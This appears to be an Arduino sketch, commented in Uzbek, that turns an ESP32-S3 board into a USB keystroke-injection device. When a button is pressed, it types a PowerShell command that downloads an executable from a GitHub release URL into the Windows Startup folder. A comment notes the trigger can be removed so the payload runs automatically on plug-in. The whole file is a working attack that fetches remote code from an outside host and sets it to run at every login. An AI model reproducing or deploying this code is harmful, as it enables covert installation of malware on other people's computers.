#include <Arduino.h>
#include <USB.h>
#include <USBHIDKeyboard.h>

USBHIDKeyboard Keyboard;

// Yuklab olinadigan fayl URL manzili va Startup ichidagi nomi
const char* FILE_URL  = "https://github.com/azizbekrakhimjonov/dmed_edit/releases/download/asd/asosiy.exe";
const char* FILE_NAME = "app.exe";

const int TRIGGER_PIN = 0;  // ESP32-S3 dagi BOOT tugmasi (GPIO0)
bool executed = false;

void typeLine(const String& text) {
  Keyboard.print(text);
  Keyboard.press(KEY_RETURN);
  delay(50);
  Keyboard.releaseAll();
  delay(120);
}

void runStartupDownload() {
  // 1. Run oynasini ochish (Win + R)
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(100);
  Keyboard.releaseAll();
  delay(800);

  // 2. PowerShell ni ishga tushirish
  typeLine("powershell");
  delay(1500);

  // 3. URL dan faylni yuklab olib, shell:startup papkasiga saqlash
  // Inglizcha klaviatura layouti asosida yoziladi
  String cmd = "$dst = Join-Path ([Environment]::GetFolderPath('Startup')) '" +
               String(FILE_NAME) +
               "'; Invoke-WebRequest -Uri '" +
               String(FILE_URL) +
               "' -OutFile $dst";

  typeLine(cmd);
}

void setup() {
  Serial.begin(115200);
  pinMode(TRIGGER_PIN, INPUT_PULLUP);

  Keyboard.begin();
  USB.begin();

  // Windows USB HID qurilmani aniqlashi uchun qisqa kutish
  delay(3000);
}

void loop() {
  // Tasodifiy ishga tushmasligi uchun BOOT (GPIO0) tugmasi bosilganda bajaradi.
  // Avtomatik darhol ishlashi uchun quyidagi if shartini olib tashlashingiz mumkin.
  if (!executed && digitalRead(TRIGGER_PIN) == LOW) {
    executed = true;
    delay(300);
    runStartupDownload();
  }
}